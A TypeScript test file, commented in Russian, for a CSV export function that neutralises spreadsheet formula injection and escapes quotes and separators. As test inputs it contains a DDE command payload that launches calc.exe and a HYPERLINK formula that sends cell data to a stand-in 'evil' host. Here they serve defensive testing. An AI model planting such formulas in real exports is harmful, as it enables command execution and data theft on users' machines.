import assert from "node:assert/strict";
import test from "node:test";
import { csv, csvCell } from "../src/lib/csv.ts";

test("формулы в выгрузке обезвреживаются", () => {
  // Имя клиент задаёт себе сам при регистрации в приложении.
  assert.equal(csvCell("=cmd|'/c calc.exe'!A1"), "'=cmd|'/c calc.exe'!A1");
  // Кавычки внутри значения удваиваются, поле берётся в кавычки — как в CSV и положено.
  assert.equal(csvCell('=HYPERLINK("http://evil/?d="&A2)'), '"\'=HYPERLINK(""http://evil/?d=""&A2)"');
  assert.equal(csvCell("+79990000000"), "'+79990000000");
  assert.equal(csvCell("@SUM(A1:A9)"), "'@SUM(A1:A9)");
  assert.equal(csvCell("-1+1"), "'-1+1");
});

test("обычные значения не портятся, кавычки и разделители экранируются", () => {
  assert.equal(csvCell("Болат"), "Болат");
  assert.equal(csvCell(null), "");
  assert.equal(csvCell(1200), "1200");
  assert.equal(csvCell('Толя "Быстрый"'), '"Толя ""Быстрый"""');
  assert.equal(csvCell("Астана; Есиль"), '"Астана; Есиль"');
});

test("строка файла собирается с BOM и CRLF", () => {
  const text = csv([["name", "Клиент"], ["phone", "Телефон"]], [{ name: "=1+1", phone: "+77011234567" }]);
  assert.ok(text.startsWith("﻿"), "Excel открывает кириллицу только с BOM");
  const [header, row] = text.replace(/^﻿/, "").trimEnd().split("\r\n");
  assert.equal(header, "Клиент;Телефон");
  assert.equal(row, "'=1+1;'+77011234567");
});
